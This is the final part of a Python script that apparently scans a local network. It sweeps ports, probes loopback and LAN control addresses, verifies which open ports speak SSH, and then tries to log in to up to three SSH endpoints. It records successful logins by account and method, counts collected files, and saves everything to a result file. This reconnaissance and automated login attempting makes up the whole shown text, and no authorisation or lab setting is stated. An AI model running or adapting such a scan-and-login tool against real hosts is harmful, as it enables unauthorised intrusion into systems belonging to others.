        result["next_port"] = ports[next_idx] if next_idx < len(ports) else None
        result["ports_total"] = len(ports)

        # Controls AFTER the sweep (7 kinds; short waits)
        if time.monotonic() < T0 + DEADLINE - 30:
            ctrls = {
                "loopback_1": ctrl_probe("127.0.0.1", 1),
                "ont_80": ctrl_probe("192.168.1.1", 80),
                "loopback_3456": ctrl_probe("127.0.0.1", 3456),
                "lan_3456": ctrl_probe("192.168.1.4", 3456),
                # live re-confirm of the previously 502-refused LAN ports
                "lan_22": ctrl_probe("192.168.1.4", 22),
                "lan_2222": ctrl_probe("192.168.1.4", 2222),
                "lan_10022": ctrl_probe("192.168.1.4", 10022),
            }
            result["controls"] = ctrls
            log({"phase": "controls", "c": {k: (v.get("kind"),
                                                v.get("nbytes"),
                                                v.get("hop"))
                                            for k, v in ctrls.items()}})

        # Phase 2: verify candidates
        verify_deadline = min(T0 + DEADLINE - 60, time.monotonic() + 900)
        recs = verify_hits(HITS, verify_deadline, result)
        eps = [r for r in recs if r.get("ssh_ok")]
        result["ssh_endpoints"] = eps
        log({"phase": "verify_done", "n": len(recs), "ssh_eps": len(eps)})

        # Phase 3: login on SSH endpoints
        for ep in eps[:3]:
            login_deadline = min(T0 + DEADLINE - 30, time.monotonic() + 240)
            try:
                try_login(ep["port"], login_deadline, result)
            except Exception as exc:
                log({"phase": "login_error", "port": ep["port"],
                     "error": type(exc).__name__ + ": " + str(exc)[:160]})
    except Exception as exc:
        log({"phase": "error", "error": type(exc).__name__ + ": " + str(exc),
             "traceback": traceback.format_exc()[-1500:]})
        result["error"] = type(exc).__name__ + ": " + str(exc)

    summary = {
        "nonce": NONCE,
        "dst_ip": DST_IP,
        "config": result.get("config"),
        "elapsed_s": round(time.monotonic() - T0, 1),
        "gate": result.get("gate"),
        "sweep": result.get("sweep"),
        "next_index": result.get("next_index"),
        "next_port": result.get("next_port"),
        "ports_total": result.get("ports_total"),
        "hits_n": len(HITS),
        "hits_kinds": dict(Counter(h.get("kind", "") for h in HITS)),
        "hits_head": HITS[:40],
        "probe_n": len(result.get("probes", [])),
        "probe_version_hits": [r["port"] for r in result.get("probes", [])
                               if r.get("version_hit") or r.get("http")
                               or r.get("ssh_ok") or r.get("adb")][:40],
        "controls": {k: {"kind": v.get("kind"), "nbytes": v.get("nbytes"),
                         "hop": v.get("hop"),
                         "head": (v.get("head") or "")[:80]}
                     for k, v in (result.get("controls") or {}).items()},
        "ssh_endpoints": [{k: v for k, v in e.items() if k != "ssh_handshakes"}
                          for e in result.get("ssh_endpoints", [])][:6],
        "login_successes": [
            {"port": x.get("port"), "account": s.get("account"),
             "method": s.get("method"), "label": s.get("label")}
            for x in result.get("login", []) for s in x.get("successes", [])][:20],
        "files_n": len(result.get("files", [])),
    }
    print("SUMMARY_9726 " + json.dumps(summary, ensure_ascii=False), flush=True)
    try:
        with open(HERE / "scan_9726_result.json", "w") as f:
            json.dump(result, f, ensure_ascii=False, indent=1)
    except Exception:
        pass


if __name__ == "__main__":
    main()
